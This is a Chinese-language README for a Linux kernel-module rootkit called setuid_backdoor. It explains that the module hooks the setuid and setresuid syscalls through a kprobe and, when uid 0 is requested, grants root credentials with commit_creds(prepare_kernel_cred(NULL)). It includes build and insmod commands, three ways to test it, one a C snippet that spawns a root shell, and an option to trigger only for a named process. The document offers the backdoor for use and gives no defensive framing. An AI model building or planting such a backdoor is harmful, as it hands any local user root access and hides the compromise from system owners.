# setuid 提权后门

## 原理

- Hook `__x64_sys_setuid` 与 `__x64_sys_setresuid` 的**入口**（kprobe pre_handler）。
- 当检测到目标 uid 为 0（如 `setuid(0)` 或 `setresuid(?,0,?)`）时，在**原 syscall 执行前**调用：
  - `commit_creds(prepare_kernel_cred(NULL))`  
  将当前进程的凭证改为 root。
- 随后原 syscall 照常执行；此时进程已是 root，权限检查会通过，调用成功。

## 编译与加载

```bash
make
sudo insmod setuid_backdoor.ko
```

## 测试

### 方式一：用提供的测试程序

```bash
gcc -o tests/test_setuid_backdoor tests/test_setuid_backdoor.c
# 以普通用户运行（或先 chown 再 setuid 运行）
./tests/test_setuid_backdoor
```

加载模块后应看到 `after setuid(0): uid=0` 并进入 root shell。

### 方式二：用系统自带的 su

```bash
# 加载模块后，任意用户执行：
su -   # 或 su root，输入任意密码（或随便输入）
# 若后门生效，配合其他手段（如 PAM 或本后门）可能提权；本模块仅处理 setuid(0) 成功。
```

### 方式三：自己写小程序

```c
#include <unistd.h>
int main(void) {
    setuid(0);   // 或 setresuid(0, 0, 0);
    setgid(0);
    execl("/bin/sh", "sh", NULL);
}
```

加载模块后运行，若后门生效会得到 root shell。

## 可选：仅特定进程触发

在 `setuid_backdoor.c` 中把 `BACKDOOR_COMM_FILTER` 改为进程名（如 `"su"`），并去掉 `#if 0`，则只有 `current->comm` 匹配该名称时才会提权。

## 卸载

```bash
sudo rmmod setuid_backdoor
```

卸载后 `setuid(0)` 将恢复为正常权限检查（普通用户会失败）。
